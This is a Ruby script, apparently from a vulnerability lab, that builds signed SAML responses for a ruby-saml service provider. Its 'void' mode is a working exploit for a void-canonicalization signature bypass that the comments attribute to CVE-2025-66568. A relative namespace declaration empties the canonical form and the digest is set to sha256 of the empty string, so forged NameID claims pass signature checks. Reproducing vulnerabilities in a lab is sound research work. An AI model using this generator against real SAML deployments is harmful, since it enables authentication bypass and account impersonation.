# Build a SAML HTTP-POST Response, signed with the throwaway IdP key, for the ruby-saml SP.
# MODE=genuine  -> a correctly enveloped-signed Assertion (digest over the real exclusive-c14n). Conforming.
# MODE=void     -> "Golden" void-canonicalization Response (CVE-2025-66568 / Fragile Lock, d0ge XSW):
#   a relative-namespace decl (xmlns:example="1") on the Response makes libxml2 exclusive-c14n of the signed
#   Assertion return "" ; the Assertion signature's Reference DigestValue is sha256("") ; the SignedInfo is
#   signed with the (trusted) IdP key. The SP computes the digest over "" -> it matches -> the signature is
#   accepted, yet the Assertion claims (NameID) are attacker-chosen. Marked reconstruction: we sign the
#   SignedInfo with the IdP key in place of harvesting an IdP signature over an empty canonical form.
require 'nokogiri'; require 'openssl'; require 'digest'; require 'base64'; require 'securerandom'; require 'time'

mode   = ENV.fetch('MODE')
nameid = ENV.fetch('NAMEID')
issuer = ENV.fetch('ISSUER')
acs    = ENV.fetch('ACS')
aud    = ENV.fetch('AUD')
reqid  = (ENV['REQID'] && !ENV['REQID'].empty?) ? ENV['REQID'] : nil
key    = OpenSSL::PKey::RSA.new(File.read('/idp/idp.key'))
cert   = OpenSSL::X509::Certificate.new(File.read('/idp/idp.crt'))
certb64 = Base64.strict_encode64(cert.to_der)

now = Time.now.utc
nb  = (now - 300).utc.iso8601
na  = (now + 600).utc.iso8601
aid = '_' + SecureRandom.hex(16)
rid = '_' + SecureRandom.hex(16)
irt = reqid ? %Q{ InResponseTo="#{reqid}"} : ''
EXC = Nokogiri::XML::XML_C14N_EXCLUSIVE_1_0
def b64(s) Base64.strict_encode64(s) end
def sha256(s) Digest::SHA256.digest(s) end

claims = %Q{<saml:Subject><saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">#{nameid}</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData#{irt} NotOnOrAfter="#{na}" Recipient="#{acs}"/></saml:SubjectConfirmation></saml:Subject><saml:Conditions NotBefore="#{nb}" NotOnOrAfter="#{na}"><saml:AudienceRestriction><saml:Audience>#{aud}</saml:Audience></saml:AudienceRestriction></saml:Conditions><saml:AuthnStatement AuthnInstant="#{now.iso8601}" SessionIndex="#{aid}"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement>}

assertion_open = %Q{<saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="#{aid}" Version="2.0" IssueInstant="#{now.iso8601}"><saml:Issuer>#{issuer}</saml:Issuer>}

if mode == 'genuine'
  # digest over the real exclusive-c14n of the signature-less assertion (enveloped transform then exc-c14n)
  bare = assertion_open + claims + '</saml:Assertion>'
  anode = Nokogiri::XML(bare).root
  digest = b64(sha256(anode.canonicalize(EXC)))
  resp_ns = %Q{xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"}
elsif mode == 'void'
  digest = b64(sha256(""))   # 47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=
  resp_ns = %Q{xmlns:example="1" xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"}
else
  STDERR.puts "unknown MODE #{mode}"; exit 2
end

signed_info = %Q{<ds:SignedInfo xmlns:ds="http://www.w3.org/2000/09/xmldsig#"><ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/><ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/><ds:Reference URI="##{aid}"><ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2000/09/xmldsig#enveloped-signature"/><ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/></ds:Transforms><ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/><ds:DigestValue>#{digest}</ds:DigestValue></ds:Reference></ds:SignedInfo>}
signature = %Q{<ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">#{signed_info}<ds:SignatureValue>__SV__</ds:SignatureValue><ds:KeyInfo><ds:X509Data><ds:X509Certificate>#{certb64}</ds:X509Certificate></ds:X509Data></ds:KeyInfo></ds:Signature>}

# enveloped: signature goes right after the Assertion's Issuer
assertion = assertion_open + signature + claims + '</saml:Assertion>'
resp = %Q{<samlp:Response #{resp_ns} ID="#{rid}" Version="2.0" IssueInstant="#{now.iso8601}" Destination="#{acs}"#{irt}><saml:Issuer>#{issuer}</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>#{assertion}</samlp:Response>}

full = Nokogiri::XML(resp)
si_node = full.at_xpath('//ds:SignedInfo', 'ds' => 'http://www.w3.org/2000/09/xmldsig#')
si_c14n = si_node.canonicalize(EXC)
sigval = b64(key.sign(OpenSSL::Digest::SHA256.new, si_c14n))
print b64(resp.sub('__SV__', sigval))
